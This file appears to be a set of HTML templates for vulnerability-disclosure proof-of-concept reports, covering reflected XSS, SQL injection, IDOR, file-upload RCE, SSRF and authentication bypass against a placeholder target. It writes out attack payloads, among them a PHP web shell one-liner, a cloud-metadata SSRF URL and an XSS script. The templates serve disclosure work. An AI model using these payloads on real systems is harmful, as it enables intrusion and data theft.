# 🔬 PoC Templates for Common Vulnerabilities

## Reflected XSS

```html
<!DOCTYPE html>
<html>
<head><title>XSS PoC</title></head>
<body>
<h2>CVE-XXXX-XXXXX: Reflected XSS in [Product] vX.X</h2>
<p><b>Target:</b> https://target.com/search?q=[PAYLOAD]</p>
<p><b>Payload:</b> <code>&lt;script&gt;alert(document.domain)&lt;/script&gt;</code></p>
<p><b>Impact:</b> Attacker can execute arbitrary JavaScript in victim's browser.</p>
<hr>
<iframe width="800" height="400" src="https://target.com/search?q=%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E"></iframe>
</body>
</html>
```

## SQL Injection (Error-Based)

```html
<!DOCTYPE html>
<html>
<head><title>SQLi PoC</title></head>
<body>
<h2>CVE-XXXX-XXXXX: SQL Injection in [Product] vX.X</h2>
<p><b>Target:</b> https://target.com/product.php?id=1</p>
<p><b>Payload:</b> <code>1' OR '1'='1</code></p>
<p><b>Impact:</b> Authentication bypass / data extraction.</p>
<h3>Steps to Reproduce:</h3>
<ol>
  <li>Visit: https://target.com/product.php?id=1</li>
  <li>Change <code>id=1</code> to <code>id=1' OR '1'='1</code></li>
  <li>Observe: All products returned / admin access gained</li>
</ol>
<h3>Screenshot Proof:</h3>
<pre>
Request: GET /product.php?id=1' OR '1'='1 HTTP/1.1
Response: 200 OK - All records returned
</pre>
</body>
</html>
```

## Broken Access Control (BAC/IDOR)

```html
<!DOCTYPE html>
<html>
<head><title>BAC PoC</title></head>
<body>
<h2>CVE-XXXX-XXXXX: Broken Access Control in [Product] vX.X</h2>
<p><b>Target:</b> https://target.com/api/user/profile</p>
<p><b>Vulnerability:</b> IDOR - User A can access User B's data by changing ID parameter</p>
<h3>Steps to Reproduce:</h3>
<ol>
  <li>Login as User A (low-privilege user)</li>
  <li>Visit: https://target.com/api/user/profile?id=1 (your own profile)</li>
  <li>Change parameter: <code>id=2</code></li>
  <li>Observe: User B's profile data is exposed</li>
</ol>
<h3>Impact:</h3>
<p>Low-privilege users can access/modify other users' sensitive data.</p>
</body>
</html>
```

## File Upload RCE

```html
<!DOCTYPE html>
<html>
<head><title>File Upload RCE PoC</title></head>
<body>
<h2>CVE-XXXX-XXXXX: Unrestricted File Upload in [Product] vX.X</h2>
<p><b>Target:</b> https://target.com/upload.php</p>
<h3>Steps to Reproduce:</h3>
<ol>
  <li>Create malicious PHP file: <code>&lt;?php system($_GET['cmd']); ?&gt;</code></li>
  <li>Upload file via /upload.php</li>
  <li>File is stored at: https://target.com/uploads/shell.php</li>
  <li>Execute: https://target.com/uploads/shell.php?cmd=id</li>
</ol>
<h3>Impact:</h3>
<p>Remote Code Execution → full server compromise.</p>
</body>
</html>
```

## SSRF

```html
<!DOCTYPE html>
<html>
<head><title>SSRF PoC</title></head>
<body>
<h2>CVE-XXXX-XXXXX: Server-Side Request Forgery in [Product] vX.X</h2>
<p><b>Target:</b> https://target.com/fetch?url=https://example.com</p>
<p><b>Payload:</b> <code>https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/</code></p>
<h3>Steps to Reproduce:</h3>
<ol>
  <li>Intercept the fetch request in Burp Suite</li>
  <li>Change URL parameter to internal IP</li>
  <li>Observe: AWS metadata exposed</li>
</ol>
<h3>Impact:</h3>
<p>Access internal services, cloud metadata, and sensitive endpoints.</p>
</body>
</html>
```

## Authentication Bypass

```html
<!DOCTYPE html>
<html>
<head><title>Auth Bypass PoC</title></head>
<body>
<h2>CVE-XXXX-XXXXX: Authentication Bypass in [Product] vX.X</h2>
<p><b>Target:</b> https://target.com/admin/dashboard.php</p>
<h3>Steps to Reproduce:</h3>
<ol>
  <li>Without logging in, directly visit: https://target.com/admin/dashboard.php</li>
  <li>Observe: Admin dashboard loads without authentication</li>
</ol>
<h3>Impact:</h3>
<p>Any unauthenticated user can access admin functionality.</p>
</body>
</html>
```
